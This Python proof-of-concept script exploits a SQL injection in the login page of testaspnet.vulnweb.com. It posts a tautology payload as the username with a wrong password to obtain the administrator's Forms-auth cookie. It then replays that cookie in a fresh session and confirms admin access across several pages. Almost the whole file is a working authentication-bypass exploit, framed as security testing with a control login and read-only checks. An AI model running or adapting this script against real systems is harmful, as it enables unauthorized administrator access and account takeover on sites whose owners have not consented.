#!/usr/bin/env python3
"""PoC: authentication bypass in login.aspx (testaspnet.vulnweb.com).

The login form posts tbUsername straight into a T-SQL WHERE clause. A tautology
makes the query return a row, the application considers the user authenticated,
and it issues a Forms-auth cookie (frmLogin) for the first record in the users
table (admin).

Demonstrated consequence: the ticket, replayed in a fresh session with no
ASP.NET_SessionId, switches every page from the anonymous view
("login  signup") to the administrator view ("logout  admin  post news").

Read-only: after the login POST the script only issues GET requests.

Usage: python3 poc_login_auth_bypass.py
"""
import re
import sys

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

BASE = "http://testaspnet.vulnweb.com"
LOGIN = BASE + "/login.aspx"
PAYLOAD = "-1' OR 3*2*1=6 AND 000725=000725 -- "
WRONG_PASS = "wrong-password-on-purpose"
PAGES = ["/default.aspx", "/about.aspx", "/ReadNews.aspx?id=1", "/Comments.aspx?id=1"]

ANON_UI = re.compile(r"login\s+signup", re.I)
AUTH_UI = re.compile(r"logout\s+admin|admin\s+post\s+news", re.I)


def form_fields(html):
    hidden, buttons = {}, []
    for m in re.finditer(r"<input\b[^>]*>", html, re.I):
        tag = m.group(0)
        name = re.search(r'name="([^"]*)"', tag, re.I)
        value = re.search(r'value="([^"]*)"', tag, re.I)
        kind = re.search(r'type="([^"]*)"', tag, re.I)
        if not name:
            continue
        kind = (kind.group(1) if kind else "text").lower()
        if kind == "hidden":
            hidden[name.group(1)] = value.group(1) if value else ""
        elif kind == "submit":
            buttons.append((name.group(1), value.group(1) if value else "Login"))
    return hidden, buttons


def view(session, path):
    r = session.get(BASE + path, timeout=30)
    text = re.sub(r"<[^>]+>", " ", r.text)
    return {
        "bytes": len(r.content),
        "anonymous": bool(ANON_UI.search(text)),
        "admin": bool(AUTH_UI.search(text)),
    }


def login(username):
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (poc-authbypass/1.0)"
    page = s.get(LOGIN, timeout=30)
    hidden, buttons = form_fields(page.text)
    data = dict(hidden)
    data["tbUsername"] = username
    data["tbPassword"] = WRONG_PASS
    for name, value in buttons:
        data[name] = value
    resp = s.post(LOGIN, data=data, timeout=30, allow_redirects=True)
    return s, resp, {c.name: c.value for c in s.cookies}


def main():
    print("[1] anonymous view")
    anon = requests.Session()
    for path in PAGES:
        print("    %-22s %s" % (path, view(anon, path)))

    print("\n[2] control login: unknown user, wrong password")
    _s, _r, ctl_cookies = login("no-such-user@example.com")
    print("    cookies=%s" % sorted(ctl_cookies))
    if ctl_cookies.get("frmLogin"):
        print("    [!] control received a ticket, aborting")
        return 2

    print("\n[3] injected login: SQL tautology, wrong password")
    _s, _r, atk_cookies = login(PAYLOAD)
    print("    cookies=%s" % sorted(atk_cookies))
    ticket = atk_cookies.get("frmLogin")
    if not ticket:
        print("    [!] no frmLogin ticket issued, bypass not present")
        return 1
    print("    ticket length=%d chars" % len(ticket))

    print("\n[4] replay only that ticket in a brand-new session")
    replay = requests.Session()
    replay.cookies.set("frmLogin", ticket)
    promoted = 0
    for path in PAGES:
        fp = view(replay, path)
        gained = fp["admin"] and not fp["anonymous"]
        promoted += 1 if gained else 0
        print("    %-22s %s  admin_view=%s" % (path, fp, gained))

    print("\n[5] result")
    print("    control got no ticket      : True")
    print("    injected login got ticket  : True")
    print("    pages promoted to admin    : %d/%d" % (promoted, len(PAGES)))
    if promoted == len(PAGES):
        print("    => AUTHENTICATION BYPASS CONFIRMED as administrator")
        return 0
    print("    => partial, treat as needs-validation")
    return 2


if __name__ == "__main__":
    sys.exit(main())
